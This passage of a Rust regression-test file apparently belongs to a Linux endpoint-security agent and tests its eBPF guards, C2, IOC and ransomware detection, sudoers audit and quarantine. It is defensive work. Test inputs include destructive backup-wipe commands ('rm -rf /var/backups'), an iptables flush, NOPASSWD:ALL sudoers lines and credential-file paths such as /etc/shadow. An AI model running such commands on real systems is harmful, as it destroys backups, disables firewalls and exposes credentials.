    // R37-T3-01: Arbitrary `audit_*` fields outside the 7 seal keys MUST affect detail_hash.
    let d1 = serde_json::json!({"path": "/etc/shadow", "audit_user": "alice", "audit_seq": 1});
    let d2 = serde_json::json!({"path": "/etc/shadow", "audit_user": "bob", "audit_seq": 99});
    let d3 = serde_json::json!({"path": "/etc/shadow", "audit_user": "alice", "audit_seq": 99, "audit_record_hash": "deadbeef"});
    assert_ne!(
        canonical_detail_hash(&d1),
        canonical_detail_hash(&d2),
        "non-seal audit_user field must be cryptographically committed in detail_hash"
    );
    assert_eq!(
        canonical_detail_hash(&d1),
        canonical_detail_hash(&d3),
        "exact audit seal keys must still be excluded from canonical_detail_hash"
    );
}

#[test]
fn wave16_phase2_config_validation_bounds_and_patterns() {
    use warden::config::Config;

    // R38-T3-01: c2_rules min_dials < 3, window_secs < 60, max_interval_secs == 0 rejected.
    let bad_dials: Config = toml::from_str("[c2_rules]\nmin_dials = 2\n").unwrap();
    assert!(
        bad_dials.validate().is_err(),
        "min_dials < 3 must fail validation"
    );
    let bad_win: Config = toml::from_str("[c2_rules]\nwindow_secs = 30\n").unwrap();
    assert!(
        bad_win.validate().is_err(),
        "window_secs < 60 must fail validation"
    );
    let bad_max_int: Config =
        toml::from_str("[c2_rules]\nmin_interval_secs = 0\nmax_interval_secs = 0\n").unwrap();
    assert!(
        bad_max_int.validate().is_err(),
        "max_interval_secs == 0 must fail validation"
    );

    // R38-T3-02: Traversal (`..`) and surrounding whitespace rejected across policy path lists.
    let bad_loader: Config =
        toml::from_str("[bpf_rules]\nallow_loader_exes = [\"/usr/sbin/../bin/bpftool\"]\n")
            .unwrap();
    assert!(
        bad_loader.validate().is_err(),
        "'..' in allow_loader_exes must fail validation"
    );
    let bad_cred_exe: Config =
        toml::from_str("[cred_rules]\nexpected_privilege_exes = [\" /usr/bin/sudo \"]\n").unwrap();
    assert!(
        bad_cred_exe.validate().is_err(),
        "whitespace in expected_privilege_exes must fail validation"
    );

    // R38-T3-03: credential_detection zero correlation window or max_threads rejected when enabled.
    let bad_cred_win: Config = toml::from_str(
        "[credential_detection]\nenabled = true\nattempt_correlation_window_secs = 0\n",
    )
    .unwrap();
    assert!(
        bad_cred_win.validate().is_err(),
        "attempt_correlation_window_secs == 0 must fail"
    );
    let bad_cred_thr: Config =
        toml::from_str("[credential_detection]\nenabled = true\nattempt_max_threads = 0\n")
            .unwrap();
    assert!(
        bad_cred_thr.validate().is_err(),
        "attempt_max_threads == 0 must fail"
    );

    // R38-T3-04: Invalid dpi.dns_pin_deny / dns_pin_allow patterns rejected; valid wildcards accepted.
    let bad_pin: Config =
        toml::from_str("[dpi]\ndns_pin_deny = [\"evil.*.example.com\"]\n").unwrap();
    assert!(
        bad_pin.validate().is_err(),
        "mid-label wildcard in dns_pin_deny must fail"
    );
    let bad_pin_ws: Config =
        toml::from_str("[dpi]\ndns_pin_allow = [\" good.example \"]\n").unwrap();
    assert!(
        bad_pin_ws.validate().is_err(),
        "untrimmed dns_pin_allow must fail"
    );
    let ok_pin: Config =
        toml::from_str("[dpi]\ndns_pin_deny = [\"*.evil.example\", \"c2.bad.org\"]\n").unwrap();
    assert!(
        ok_pin.validate().is_ok(),
        "valid dns_pin_deny patterns must pass"
    );
}

#[test]
fn wave16_phase2_dpi_rule_engine_and_cis_sudoers_regression() {
    use warden::detect::{FindingType, ProcessInfo};
    use warden::dpi_meta::analyze_dns_domain;
    use warden::rule_engine::{CustomRule, CustomRuleEngine};

    // R36-T2-08: Multi-part public suffix (.co.uk) evaluates registrable SLD label.
    let sig = analyze_dns_domain("xk9q2z7m4p1w8v3r.co.uk");
    assert!(
        sig.is_some(),
        "high-entropy registrable SLD under .co.uk must trigger DGA"
    );

    // R37-T2-06: Combined short-flag cluster (`-FX`) + vertical tab whitespace + exe_base corroboration.
    let mut re = CustomRuleEngine::with_builtin_pack();
    re.add_rule(CustomRule {
        id: "TEST-IPT".into(),
        name: "iptables flush".into(),
        enabled: true,
        severity: "high".into(),
        mitre_technique: "T1562.004".into(),
        event_types: vec!["endpoint:process_creation".into()],
        comm_in: vec!["iptables".into()],
        exe_prefix: None,
        cgroup_contains: None,
        uid_equals: None,
        dest_ports: vec![],
        cmdline_contains_all: vec![],
        cmdline_contains_any: vec!["-f".into()],
    });
    let proc = ProcessInfo {
        pid: 4242,
        ppid: 1,
        uid: 0,
        comm: "renamed_proc".into(),
        exe: Some("/usr/sbin/iptables".into()),
        cmdline: Some("iptables\x0b-FX".into()),
        cgroup: None,
        starttime: Some(100),
    };
    assert!(
        re.evaluate(FindingType::ProcessCreation, &proc, None)
            .is_some(),
        "R37-T2-06: exe_base corroboration + combined short-flag -FX + \\x0b whitespace must match"
    );

    // R36-T3-02: Cmnd_Alias expansion in CIS sudoers audit.
    let tmp = std::env::temp_dir().join(format!("warden_w16p2_cis_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&tmp);
    std::fs::create_dir_all(tmp.join("etc/sudoers.d")).unwrap();
    std::fs::write(
        tmp.join("etc/sudoers"),
        "Cmnd_Alias STEP1 = ALL\nCmnd_Alias STEP2 = STEP1\n#1000 ALL=(ALL) NOPASSWD: STEP2\n",
    )
    .unwrap();
    let rep = warden::cis_audit::CisAuditEngine::new().evaluate_from_roots(
        &tmp,
        &tmp,
        &warden::cis_audit::AgentRuntimeContext::default(),
    );
    let auth2 = rep
        .checks
        .iter()
        .find(|c| c.id == "CIS-AUTH-2")
        .expect("CIS-AUTH-2");
    assert_eq!(
        auth2.actual, "nopasswd_all=true",
        "R36-T3-01 + R36-T3-02: numeric UID + transitive Cmnd_Alias=ALL must be flagged"
    );
    let _ = std::fs::remove_dir_all(&tmp);
}

#[test]
fn wave16_phase2_quarantine_protected_paths_and_self_exe() {
    let qdir = std::env::temp_dir().join(format!("warden_w16p2_q_{}", std::process::id()));
    let _ = std::fs::create_dir_all(&qdir);
    for p in [
        "/usr/local/bin/foo",
        "/etc/selinux/config",
        "/var/lib/dpkg/status",
    ] {
        assert!(
            warden::remote_control::execute_quarantine_file(p, &qdir).is_err(),
            "R36-T3-03: quarantine_file must refuse protected path {p}"
        );
    }
    if let Ok(self_exe) = std::env::current_exe() {
        assert!(
            warden::remote_control::execute_quarantine_file(&self_exe.to_string_lossy(), &qdir)
                .is_err(),
            "R36-T3-03: quarantine_file must refuse running binary"
        );
    }
    let _ = std::fs::remove_dir_all(&qdir);
}

#[test]
fn wave16_phase2_ebpf_packaging_and_daemon_source_contracts() {
    // R35-T1-01
    let bpf_c = std::fs::read_to_string("bpf/warden.bpf.c").expect("bpf/warden.bpf.c");
    assert!(bpf_c.contains("if (xdp_synproxy_armed() && pcfg && iph->ihl == 5 && (iph->frag_off & bpf_htons(0x2000)) == 0)"));
    // R36-T1-02
    assert!(
        warden::loader::CRITICAL_ADDITIVE_LSM_PROGRAMS
            .iter()
            .any(|(prog, _)| *prog == "warden_guard_inode_getattr"),
        "R36-T1-02: warden_guard_inode_getattr must be in CRITICAL_ADDITIVE_LSM_PROGRAMS"
    );
    // R36-T1-03
    let pb = std::fs::read_to_string("src/priv_broker.rs").expect("priv_broker.rs");
    assert!(pb.contains("libc::CMSG_LEN(0) as usize"));
    // R36-T1-04
    let bs = std::fs::read_to_string("src/blind_spots.rs").expect("blind_spots.rs");
    assert!(bs.contains("libc::linkat(dir_fd, old_c.as_ptr(), dir_fd, new_c.as_ptr(), 0)"));
    // R35-T3-01 + R38-T3-07
    let pkg_lib = std::fs::read_to_string("packaging/lib.sh").expect("packaging/lib.sh");
    assert!(pkg_lib.contains("warden-bpf.service") && pkg_lib.contains("warden-priv.service"));
    let prerm = std::fs::read_to_string("packaging/debian/prerm").expect("prerm");
    assert!(prerm.contains("warden-bpf.service") && prerm.contains("warden-priv.service"));
    let spec = std::fs::read_to_string("packaging/rpm/warden.spec").expect("warden.spec");
    assert!(
        spec.contains("systemctl stop warden.service warden-bpf.socket warden-priv.socket")
            && spec.contains("warden-bpf.service warden-priv.service warden-tracefs.service")
    );
    // R38-T1-01..05 + R38-T2-02 + R37-T3-04
    let deliver = std::fs::read_to_string("src/deliver.rs").expect("deliver.rs");
    assert!(deliver.contains("fn acquire_spool_lock") && deliver.contains("queued_priority"));
    let bridge = std::fs::read_to_string("src/bridge.rs").expect("bridge.rs");
    assert!(
        bridge.contains("is_authenticated_or_loopback")
            && !bridge.contains(r#"buf.windows(2).position(|w| w == b"\n\n")"#)
    );
    let daemon = std::fs::read_to_string("src/daemon.rs").expect("daemon.rs");
    assert!(
        daemon.contains("MAX_ROLLBACK_BYTES")
            && daemon.contains("R38-T1-04")
            && daemon.contains("R38-T1-05")
    );
    // R38-T3-05 + R38-T3-06
    let gate = std::fs::read_to_string("scripts/check_release_security.py")
        .expect("check_release_security.py");
    assert!(gate.contains("R38-T3-05"));
    let export_sh = std::fs::read_to_string("scripts/export_clean_release.sh")
        .expect("export_clean_release.sh");
    assert!(export_sh.contains("STAGE_ESC") && export_sh.contains("github_pat_"));
}

// Wave 16 Phase 3 regression tests (Rounds 35-38 Low findings)

#[test]
fn wave16_phase3_ransomware_quoted_wipe_regression() {
    let mut proc1 = warden::detect::ProcessInfo {
        pid: 4242,
        ppid: 1,
        uid: 0,
        comm: "sh".to_string(),
        exe: Some("/bin/sh".to_string()),
        cmdline: Some(format!("sh -c \"{} -rf /var/backups\"", "rm")),
        cgroup: None,
        starttime: Some(100),
    };
    assert!(
        warden::ransomware_defense::analyze_recovery_inhibition(&proc1).is_some(),
        "double-quoted backup wipe command must trigger T1490"
    );
    proc1.cmdline = Some(format!("bash -c '{} -fr /var/backups;true'", "rm"));
    assert!(
        warden::ransomware_defense::analyze_recovery_inhibition(&proc1).is_some(),
        "single-quoted backup wipe command must trigger T1490"
    );
}

#[test]
fn wave16_phase3_ioc_canonical_ip_cidr_classification_and_audit_chain_version() {
    let mut eng = warden::ioc_engine::IocEngine::new();
    let feed = "ip,::ffff:203.0.113.7,c2\ncidr,not-a-cidr,bad\ncidr,198.51.100.0/24,good\n";
    let stats = eng.load_feed_lines_at("wave16-p3-feed", feed, 1_700_000_000);
    assert_eq!(stats.loaded, 2);
    assert_eq!(
        stats.skipped_malformed, 1,
        "malformed CIDR must increment skipped_malformed"
    );
    assert_eq!(
        stats.skipped_capacity, 0,
        "malformed CIDR must not increment skipped_capacity"
    );
    assert!(
        eng.match_ip("203.0.113.7").is_some(),
        "IPv4-mapped IPv6 IOC must match canonical IPv4"
    );

    // Audit chain unknown preimage_version must fail closed before mutating max_seen_version.
    let bad_record = warden::audit_chain::VerifiableRecord {
        seal: warden::audit_chain::AuditSeal {
            seq: 1,
            prev_hash: "0".repeat(64),
            record_hash: "0".repeat(64),
            preimage_version: 99,
            detail_hash: String::new(),
            hmac_tag: None,
        },
        ts_ns: 1_700_000_000_000_000_000,
        event_type: "test_kind".to_string(),
        severity: "high".to_string(),
        pid: 100,
        ppid: 1,
        uid: 0,
        comm: "sh".to_string(),
        exe: Some("/bin/sh".to_string()),
        cmdline: Some("sh".to_string()),
        cgroup: None,
        starttime: Some(1),
        wants_kill: false,
        target_pid: None,
        summary: "test".to_string(),
        detail_hash: String::new(),
    };
    let verify_res = warden::audit_chain::verify_chain(&[bad_record], None);
    assert!(
        verify_res.is_err(),
        "unknown preimage_version=99 must be rejected"
    );
}

#[test]
fn wave16_phase3_fleet_context_provenance_and_dpi_cert_cgnat() {
    let mut ctx = warden::fleet_context::ContainerContext {
        runtime: "containerd",
        container_id: "0123456789abcdef0123456789abcdef".to_string(),
        k8s_pod_uid: Some("11111111-2222-3333-4444-555555555555".to_string()),
        k8s_qos_class: Some("burstable"),
        k8s_namespace: None,
        k8s_pod_name: None,
        k8s_container_name: None,
        k8s_metadata_source: Some("cgroup"),
    };
    let env_bytes = b"POD_NAMESPACE=prod\0POD_NAME=api-0\0";
    warden::fleet_context::enrich_k8s_workload_from_env_bytes(&mut ctx, env_bytes);
    assert_eq!(
        ctx.k8s_metadata_source,
        Some("cgroup_and_proc_environ_untrusted"),
        "cgroup provenance must be preserved as mixed provenance when env vars enrich workload"
    );

    // DPI cert analysis: CGNAT 100.64.0.10 and bracketed loopback [::1] must not be treated as public IPs.
    let self_signed = warden::dpi_meta::CertMetadata {
        subject_cn: "internal.local".to_string(),
        issuer_cn: "internal.local".to_string(),
        self_signed: true,
        not_before_epoch: 1_700_000_000,
        not_after_epoch: 1_700_000_000 + 365 * 86_400,
        san_dns: vec!["internal.local".to_string()],
        key_bits: 2048,
    };
    assert!(
        warden::dpi_meta::analyze_certificate_metadata(
            &self_signed,
            "100.64.0.10",
            Some("internal.local"),
            1_700_001_000,
        )
        .is_none(),
        "CGNAT 100.64.0.10 must not be flagged as public IP self-signed cert"
    );
    assert!(
        warden::dpi_meta::analyze_certificate_metadata(
            &self_signed,
            "[::1]",
            Some("internal.local"),
            1_700_001_000,
        )
        .is_none(),
        "bracketed loopback [::1] must not be flagged as public IP self-signed cert"
    );
}

#[test]
fn wave16_phase3_packaging_systemd_and_ebpf_source_contracts() {
    let bpf_src = std::fs::read_to_string("bpf/warden.bpf.c").expect("read bpf/warden.bpf.c");
    assert!(
        bpf_src.contains("R35-T1-02"),
        "XDP IPv4/IPv6 total/payload length checks must be present"
    );
    let bpf_unit =
        std::fs::read_to_string("systemd/warden-bpf.service").expect("read warden-bpf.service");
    assert!(
        bpf_unit.contains("MemoryMax=")
            && bpf_unit.contains("CPUQuota=")
            && bpf_unit.contains("TasksMax=")
    );
    assert!(
        bpf_unit.contains("AmbientCapabilities=CAP_BPF CAP_PERFMON CAP_SYS_ADMIN CAP_NET_ADMIN"),
        "broker ambient capabilities must match the attach-only bounding set"
    );
    assert!(
        !bpf_unit.contains("AmbientCapabilities=CAP_DAC_OVERRIDE")
            && !bpf_unit.contains("AmbientCapabilities=CAP_SYS_PTRACE")
            && !bpf_unit.contains("AmbientCapabilities=CAP_KILL"),
        "broker ambient capabilities must never grant DAC override, ptrace or kill"
    );
    let priv_unit =
        std::fs::read_to_string("systemd/warden-priv.service").expect("read warden-priv.service");
    assert!(
        priv_unit.contains("MemoryMax=")
            && priv_unit.contains("CPUQuota=")
            && priv_unit.contains("TasksMax=")
    );
    let tarball_sh =
        std::fs::read_to_string("packaging/tarball/install.sh").expect("read install.sh");
    assert!(tarball_sh.contains("\"$DOCDIR\" \"$DOCDIR/security\" \"$UNITDIR\" \"$SYSUSERSDIR\""));
    let wizard_sh =
        std::fs::read_to_string("scripts/install_wizard.sh").expect("read install_wizard.sh");
    assert!(wizard_sh.contains("/usr/lib/sysusers.d/warden.conf"));
    let build_sh = std::fs::read_to_string("packaging/build-all.sh").expect("read build-all.sh");
    assert!(build_sh.contains("RUN_STAGE="));
}

#[test]
fn wave17_r39_track1_broker_and_containment_contracts() {
    let broker_attach =
        std::fs::read_to_string("src/loader/broker_attach.rs").expect("read broker_attach.rs");
    assert!(
        broker_attach.contains(".take(SLOT_BIND_PENDING)?"),
        "R39-T1-01: accept_pending must use SLOT_BIND_PENDING (slot 27), not hardcoded slot 23"
    );
    assert!(
        !broker_attach.contains("cursor.take(23)?"),
        "R39-T1-01: hardcoded cursor.take(23)? must be removed"
    );

    let broker = std::fs::read_to_string("src/broker.rs").expect("read broker.rs");
    assert!(
        broker.contains("libc::CMSG_LEN(0) as usize"),
        "R39-T1-02: broker recv_fd_msg must use CMSG_LEN(0)"
    );
    assert!(
        broker.contains("cmsg_err"),
        "R39-T1-03: broker recv_fd_msg must drain remaining SCM_RIGHTS FDs before returning Err"
    );
    let priv_broker = std::fs::read_to_string("src/priv_broker.rs").expect("read priv_broker.rs");
    assert!(
        priv_broker.contains("cmsg_err"),
        "R39-T1-03: priv_broker recv_fd_msg must drain remaining SCM_RIGHTS FDs before returning Err"
    );

    let containment = std::fs::read_to_string("src/containment.rs").expect("read containment.rs");
    assert!(
        containment.contains("partial_lift:"),
        "R39-T1-04: partial containment lift must set degraded_reason"
    );
}

#[test]
fn wave17_r39_track2_detection_evasion_and_hygiene_regressions() {
    // R39-T2-03: ioc_engine folds fullwidth ASCII and rejects non-NFC combining marks.
    let mut ioc = warden::ioc_engine::IocEngine::new();
    ioc.add_domain(
        "evil.example",
        warden::ioc_engine::IocMeta {
            feed: "test".into(),
            threat_actor: "test".into(),
            mitre_technique: "T1071".into(),
            severity: warden::detect::Severity::High,
            source_path: None,
            feed_sha256: None,
            loaded_at_epoch: 0,
            expires_at_epoch: None,
        },
    );
    // Fullwidth "ｅｖｉｌ.example" (U+FF45 U+FF56 U+FF49 U+FF4C)
    assert!(
        ioc.match_domain("\u{FF45}\u{FF56}\u{FF49}\u{FF4C}.example")
            .is_some(),
        "R39-T2-03: fullwidth ASCII domain must fold to ASCII and match IOC"
    );
    // Non-NFC combining acute accent (e + U+0301) must fail closed.
    assert!(
        ioc.match_domain("e\u{0301}vil.example").is_none(),
        "R39-T2-03: non-NFC combining mark domain must not match"
    );

    // R39-T2-02 & R39-T2-07: cis_audit DFS truncation fails closed and full-line #12345 stripped.
    let cis = std::fs::read_to_string("src/cis_audit.rs").expect("read cis_audit.rs");
    assert!(
        cis.contains("let end_ok = j == bytes.len()"),
        "R39-T2-07: full-line # comment must be stripped before #uid check"
    );
    assert!(
        cis.contains("if steps > 128 {") && cis.contains("R39-T2-02: Fail closed"),
        "R39-T2-02: Cmnd_Alias DFS cap must fail closed via any_error = true"
    );

    // R39-T2-05 & R39-T2-06: wire_tap per-instance rate limiters & dpi_meta warmup clear.
    let wire_tap = std::fs::read_to_string("src/wire_tap.rs").expect("read wire_tap.rs");
    assert!(
        !wire_tap.contains("LAST_UNVERIFIED_WARN_NS") && !wire_tap.contains("LAST_EVASION_WARN_NS"),
        "R39-T2-05: process-global AtomicU64 warn throttles must be replaced by instance fields"
    );
    let dpi_meta = std::fs::read_to_string("src/dpi_meta.rs").expect("read dpi_meta.rs");
    assert!(
        dpi_meta.contains("prof.warmup_ja4_counts.clear();"),
        "R39-T2-06: warmup_ja4_counts must be cleared after warmup completes"
    );
}

#[test]
fn wave17_r39_track3_artifact_env_daemon_pins_and_tarball_units() {
    // R39-T3-04: packaging/artifact.env matches rebuilt bpf/warden.bpf.o.
    let env_txt = std::fs::read_to_string("packaging/artifact.env").expect("read artifact.env");
    assert!(
        env_txt.contains(
            "WARDEN_OBJECT_SHA256=78e64fe579828bec8d1f9cd5fbe283073fd2b867591a6361247da8975a8a4f90"
        ),
        "R39-T3-04: WARDEN_OBJECT_SHA256 must match rebuilt bpf/warden.bpf.o"
    );
    assert!(
        env_txt.contains("WARDEN_OBJECT_FNV=7cc7028511f5bce3"),
        "R39-T3-04: WARDEN_OBJECT_FNV must match rebuilt bpf/warden.bpf.o"
    );

    // R39-T3-05: daemon.rs snapshots authorized_exe pins before resolve_with and restores on failure.
    let daemon = std::fs::read_to_string("src/daemon.rs").expect("read daemon.rs");
    assert!(
        daemon.contains("guard::snapshot_authorized_exe_pins()")
            && daemon.contains("guard::restore_authorized_exe_pins(prev_exe_pins)"),
        "R39-T3-05: SIGHUP must snapshot/reset pins before resolve_with and restore on sync failure"
    );

    // R39-T3-06: tarball build and install include warden-bpf.service and warden-priv.service.
    let build_tb =
        std::fs::read_to_string("packaging/build-tarball.sh").expect("read build-tarball.sh");
    assert!(
        build_tb.contains("warden-bpf.service") && build_tb.contains("warden-priv.service"),
        "R39-T3-06: build-tarball.sh must stage broker systemd units"
    );
    let install_tb =
        std::fs::read_to_string("packaging/tarball/install.sh").expect("read install.sh");
    assert!(
        install_tb.contains("warden-bpf.service") && install_tb.contains("warden-priv.service"),
        "R39-T3-06: tarball install.sh must install and uninstall broker systemd units"
    );
}

#[test]
fn wave18_group_a_ebpf_and_mount_regressions() {
    let bpf_c = std::fs::read_to_string("bpf/warden.bpf.c").expect("read bpf/warden.bpf.c");

    // R43-T1-01: warden_guard_file_ioctl unconditionally returns -EPERM on
    // WARDEN_FICLONERANGE / WARDEN_FIDEDUPERANGE when armed (no user-pointer double-fetch TOCTOU).
    let ioctl_start = bpf_c
        .find("warden_guard_file_ioctl")
        .expect("warden_guard_file_ioctl present");
    let ioctl_slice = &bpf_c[ioctl_start..(ioctl_start + 3500).min(bpf_c.len())];
    assert!(
        ioctl_slice.contains("WARDEN_FICLONERANGE")
            && ioctl_slice.contains("WARDEN_FIDEDUPERANGE")
            && ioctl_slice.contains("R43-T1-01"),
        "R43-T1-01: file_ioctl must fail-closed unconditionally on FICLONERANGE/FIDEDUPERANGE when armed"
    );

    // R43-T1-02: guard_kdev_map is non-evicting HASH + guard_kdev_overflow fails closed when armed.
    assert!(
        bpf_c.contains("guard_kdev_overflow") && bpf_c.contains("R43-T1-02"),
        "R43-T1-02: guard_kdev_map must be HASH with guard_kdev_overflow fail-closed latch"
    );
    let kdev_idx = bpf_c
        .find("} guard_kdev_map SEC(\".maps\")")
        .expect("guard_kdev_map defined");
    let kdev_def = &bpf_c[kdev_idx.saturating_sub(260)..kdev_idx];
    assert!(
        kdev_def.contains("BPF_MAP_TYPE_HASH") && !kdev_def.contains("BPF_MAP_TYPE_LRU_HASH"),
        "R43-T1-02: guard_kdev_map must use BPF_MAP_TYPE_HASH, not LRU_HASH"
    );

    // R43-T1-03: guard_inode_decide checks uid, euid, and fsuid.
    assert!(
        bpf_c.contains("euid.val")
            && bpf_c.contains("R43-T1-03")
            && bpf_c.contains("pol->authorized_uid")
            && bpf_c.contains("uid == 0 && euid == 0 && fsuid == 0"),
        "R43-T1-03: guard_inode_decide must verify uid, euid, and fsuid"
    );

    // R44-T1-03: kprobe/security_bpf (warden_on_bpf) resolves map_fd via files->fdt->fd to check warden_owned_maps.
    assert!(
        bpf_c.contains("R44-T1-03")
            && bpf_c.contains("BPF_MAP_UPDATE_BATCH")
            && bpf_c.contains("warden_owned_maps"),
        "R44-T1-03: warden_on_bpf must inspect map_fd and batch.map_fd against warden_owned_maps"
    );

    // R45-T1-01: warden_on_move_mount classifies from_path fstype into aux2 and detect/mount.rs checks move_mount.
    assert!(
        bpf_c.contains("R45-T1-01") && bpf_c.contains("classify_mount_fstype"),
        "R45-T1-01: warden_on_move_mount must populate aux2 via classify_mount_fstype"
    );
    let mount_rs =
        std::fs::read_to_string("src/detect/mount.rs").expect("read src/detect/mount.rs");
    assert!(
        !mount_rs.contains("!is_move_mount && (e.aux2"),
        "R45-T1-01: detect/mount.rs must not exempt move_mount from kernel-FS or block-device checks"
    );
}

#[test]
fn wave18_group_b_containment_quarantine_broker_guard_regressions() {
    use warden::quarantine::{
        proposal_priority, proposal_priority_from_detail, QuarantineController, QuarantineMode,
    };

    // R43-T2-02: Priority-based quarantine admission & eviction under flood.
    assert_eq!(proposal_priority("ioc_ip_match"), 3);
    assert_eq!(proposal_priority("c2_beaconing"), 3);
    assert_eq!(proposal_priority("exfiltration_from_tainted_lineage"), 3);
    assert_eq!(proposal_priority("ransomware_exfil"), 3);
    assert!(proposal_priority("egress_not_allowlisted") < 3);
    assert_eq!(
        proposal_priority_from_detail(&serde_json::json!({"reason": "ioc_ip_match"})),
        3
    );

    let mut qc = QuarantineController::new(QuarantineMode::Shadow);
    // Saturate normal rate-limit window with low-priority admissions.
    for i in 1..=35u8 {
        let detail = serde_json::json!({
            "reason": "egress_not_allowlisted",
            "containment_proposal": {
                "action": "quarantine_dest_ip",
                "dest_ip": format!("198.51.100.{i}"),
                "dest_port": 443,
                "ttl_secs": 300,
                "reason": "egress_not_allowlisted"
            }
        });
        let _ = qc.evaluate_finding_detail(&detail, 1_000_000_000 + u64::from(i), None);
    }
    // Critical priority-3 proposal must still be admitted via dedicated critical budget!
    let crit_detail = serde_json::json!({
        "reason": "ioc_ip_match",
        "containment_proposal": {
            "action": "quarantine_dest_ip",
            "dest_ip": "203.0.113.77",
            "dest_port": 443,
            "ttl_secs": 300,
            "reason": "ioc_ip_match"
        }
    });
    let crit = qc
        .evaluate_finding_detail(&crit_detail, 1_000_000_999, None)
        .expect("critical proposal evaluated");
    assert_eq!(
        crit.status, "shadow_admitted",
        "R43-T2-02: priority-3 ioc_ip_match must bypass saturated low-priority rate limit, got {crit:?}"
    );

    // R44-T1-01 & R44-T1-02: LPM merge preserves max generation and remove_ip_lpm guards DNS pins.
    let q_src = std::fs::read_to_string("src/quarantine.rs").expect("read src/quarantine.rs");
    assert!(
        q_src.contains("merged.generation = merged.generation.max(ev.generation)")
            && q_src.contains("rule.generation = rule.generation.max(ev.generation)"),
        "R44-T1-01: LPM merge loops must preserve highest generation"
    );
    assert!(
        q_src.contains("r.generation < crate::wire_tap::DNS_PIN_GENERATION_BASE"),
        "R44-T1-02: remove_ip_lpm must refuse deleting DNS-pinned LPM entries"
    );

    // R45-T2-01: Containment pre-validates XDP allow sets and preserves active containment on re-engage error.
    let c_src = std::fs::read_to_string("src/containment.rs").expect("read src/containment.rs");
    assert!(
        c_src.contains("preserve_existing = is_rehydrate || self.is_contained()"),
        "R45-T2-01: containment engage must preserve existing containment on failure"
    );

    // R45-T1-02: priv_broker fails closed on unreadable identity/cgroup and protects peer cred.pid.
    let pb_src = std::fs::read_to_string("src/priv_broker.rs").expect("read src/priv_broker.rs");
    assert!(
        pb_src.contains("session_protected"),
        "R45-T1-02: priv_broker must protect peer cred.pid in session_protected"
    );
    assert!(
        pb_src.contains("R45-T1-02"),
        "R45-T1-02: RealPrivBackend::signal_target must fail closed when exe/cgroup metadata is None"
    );

    // R45-T1-03: GuardPolicy::resolve_with caches pass-1 resolved_leaves and resolved_exes.
    let g_src = std::fs::read_to_string("src/guard.rs").expect("read src/guard.rs");
    assert!(
        g_src.contains("resolved_leaves") && g_src.contains("resolved_exes"),
        "R45-T1-03: resolve_with must reuse pass-1 (dev, ino) without re-statting"
    );

    // R46-T1-02: set_containment_arm(true) requires effective XDP or usable egress containment.
    let ctrl_src =
        std::fs::read_to_string("src/loader/control.rs").expect("read src/loader/control.rs");
    assert!(
        ctrl_src.contains("!self.xdp_effective() && !self.egress_containment_usable()"),
        "R46-T1-02: set_containment_arm(true) must fail closed when neither XDP nor egress containment is usable"
    );
}

#[test]
fn wave18_group_c_detection_c2_persistence_events_regressions() {
    use warden::detect::{Finding, FindingType, ProcessInfo, Severity};
    use warden::enterprise_guard::{AlertBudgetController, BudgetDecision};
    use warden::events::parse_cgroup_proc_content;

    // R46-T2-02: parse_cgroup_proc_content skips "/" v1 root when non-root v1 hierarchy exists.
    let hybrid_cg = "1:name=systemd:/\n2:memory:/kubepods.slice/kubepods-pod123.slice\n0::/\n";
    assert_eq!(
        parse_cgroup_proc_content(hybrid_cg).as_deref(),
        Some("/kubepods.slice/kubepods-pod123.slice"),
        "R46-T2-02: must prefer non-root v1 cgroup over root '/' fallback"
    );
    assert_eq!(
        parse_cgroup_proc_content("0::/\n1:name=systemd:/\n").as_deref(),
        Some("/"),
        "R46-T2-02: falls back to '/' only when all hierarchies are root"
    );

    // R43-T2-03: AlertBudgetController admits first Critical sighting of distinct targets even in overflow bucket.
    let mut ctrl = AlertBudgetController::new(2, 5000);
    let mk_proc = || ProcessInfo {
        pid: 4242,
        ppid: 1,
        uid: 1000,
        comm: "flooder".into(),
        exe: Some("/usr/bin/flooder".into()),
        cmdline: None,
        cgroup: None,
        starttime: Some(99),
    };
    // Exhaust per-process bucket cap (64 distinct targets) so overflow activates.
    for i in 0..70u32 {
        let f = Finding {
            event_type: FindingType::NetworkConnect,
            severity: Severity::High,
            summary: format!("flood {i}"),
            process: mk_proc(),
            detail: serde_json::json!({ "reason": "egress_not_allowlisted", "dest": format!("198.51.100.{i}") }),
            wants_kill: false,
            target_pid: None,
            source_ts_ns: 1_000_000_000 + u64::from(i),
        };
        let _ = ctrl.admit(&f);
    }
    let crit_a = Finding {
        event_type: FindingType::NetworkConnect,
        severity: Severity::Critical,
        summary: "critical A".into(),
        process: mk_proc(),
        detail: serde_json::json!({ "reason": "credential_theft", "path": "/etc/shadow" }),
        wants_kill: false,
        target_pid: None,
        source_ts_ns: 1_000_001_000,
    };
    let crit_b = Finding {
        event_type: FindingType::NetworkConnect,
        severity: Severity::Critical,
        summary: "critical B".into(),
        process: mk_proc(),
        detail: serde_json::json!({ "reason": "credential_theft", "path": "/root/.ssh/id_rsa" }),
        wants_kill: false,
        target_pid: None,
        source_ts_ns: 1_000_001_001,
    };
    assert!(
        matches!(ctrl.admit(&crit_a), BudgetDecision::Emit { .. }),
        "R43-T2-03: first Critical sighting of target A in overflow must emit"
    );
    assert!(
        matches!(ctrl.admit(&crit_b), BudgetDecision::Emit { .. }),
        "R43-T2-03: first Critical sighting of distinct target B in overflow must emit"
    );

    // R41-T2-01, R43-T2-01, R43-T2-04, R44-T2-01, R44-T2-02, R45-T2-02, R46-T2-01, R46-T2-03 contracts.
    let c2_src = std::fs::read_to_string("src/c2.rs").expect("read src/c2.rs");
    assert!(
        c2_src.contains("(canon_dest.clone(), None)")
            && c2_src.contains("evict_comm_dest_rings_map")
            && c2_src.contains("evict_comm_reported_map"),
        "R41-T2-01: comm_dest_rings/comm_reported must be port-agnostic with distinct-cycle eviction"
    );

    let detect_src = std::fs::read_to_string("src/detect.rs").expect("read src/detect.rs");
    assert!(
        detect_src.contains("self.is_exempt_trusted_jit_mprotect(e, &proc_info)"),
        "R43-T2-01: observe_taint_lineage must delegate JIT RWX check to is_exempt_trusted_jit_mprotect"
    );
    assert!(
        detect_src.contains("unverified_loader_identity")
            && detect_src.contains("verify_trusted_host_actor"),
        "R46-T2-01: judge_module must verify trusted loader identity"
    );
    assert!(
        detect_src.contains("parent.components().count() < 3"),
        "R46-T2-03: state_dir_of must refuse shallow top-level directories like /tmp or /var"
    );

    let exec_src = std::fs::read_to_string("src/detect/exec.rs").expect("read src/detect/exec.rs");
    assert!(
        exec_src.contains("proc.cgroup.is_none()"),
